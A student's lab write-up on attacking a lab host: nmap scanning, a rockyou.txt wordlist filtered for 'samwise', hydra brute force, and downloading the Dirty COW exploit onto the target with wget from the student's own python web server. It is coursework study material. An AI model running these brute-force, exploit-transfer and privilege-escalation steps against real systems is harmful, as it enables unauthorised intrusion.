In this lab we determined the 2 versions exposed by cupcake using *nmap -sV 10.0.5.23*. the -sV extension shows the specific version of ports 22 and 80, which are ssh and apache. 
<img width="1116" height="326" alt="Screenshot 2025-09-22 144551" src="https://github.com/user-attachments/assets/7a477d9a-c006-42fb-9619-aee2a6af8557" />

For the nmaptocsv part, we had to download **pipx** to run *pipx install nmaptocsv* because it wouldn't download otherwise. I then ran the command *sudo nmap 10.0.5.23 -sV -F -sT > top100.txt* to go through the first 100 open ports of 10.0.5.23 and store them in a textfile, with the versions, services, and protocols of each port.
<img width="587" height="54" alt="Screenshot 2025-09-22 151445" src="https://github.com/user-attachments/assets/c8c42ff3-fcbe-4a10-9e8d-76cf9effcb0a" />
 
I then ran **nmaptocsv -i top100.txt -d ","** to separate each piece of data in the top100.txt file by a comma,
<img width="804" height="132" alt="Screenshot 2025-09-22 151507" src="https://github.com/user-attachments/assets/143fc2ac-a3b0-4a00-86c7-bdac1ad5a3c5" />

to which I then copied into a google spreadsheet
<img width="757" height="141" alt="Screenshot 2025-09-22 151702" src="https://github.com/user-attachments/assets/f35eb88d-3892-4dec-b29a-91a0cf1b0ff9" />

For the generation of a list of passwords, went into **/usr/share/wordlists** to find the file **rockyou.txt.gz** which i decompressed with the gzip command

I then ran the command *grep -i samwise /usr/share/wordlists/rockyou.txt > rockyousmaller.txt* to take every password with the word **samwise** and put it in a different file, narrowing my password options down by around 14 million
<img width="918" height="111" alt="image" src="https://github.com/user-attachments/assets/991db6ec-651f-4224-b3fb-59f04707acfc" />

Transferring the files took a lot of time. I ran *searchsploit Linux Kernal 2.6* to find a specific line that said **DIRTY COW** (specifically the one with *PTRACE* and *Privilege Escalation* in the name)

I then ran the command *searchsploit -m 40839* to copy it in my directory and then *python3 -m http.server 8086* to start a python host server thingy

In a different command line, I SSH'd into cupcake with the login and password I found earlier and connected to the hosted server using the command *wegt http://10.0.17.95:8086/40839.c* to find the file and bring it to the other side

(There was a video we were given, you may have it too. If u don't, sorry)

This lab taught me a lot about how to hack into a server using a brute force method. It also taught me a bunch of other commands like **hydra** and also introduced my to **rockyou.txt**. It was good experience figuring out how to not only get into a system, but also creating my own privileged user on said system in order to find a file

****

|NMAP||
|-|-|
|-sV| Finds the versions |
|-F| Narrows the default 1000 port scan to 100|

|HYDRA||
|-|-|
|-l| login |
|-p| password |
|-t| Task, or number of connects in parallel per target (Hydra uses threads to launch multiple attacks)|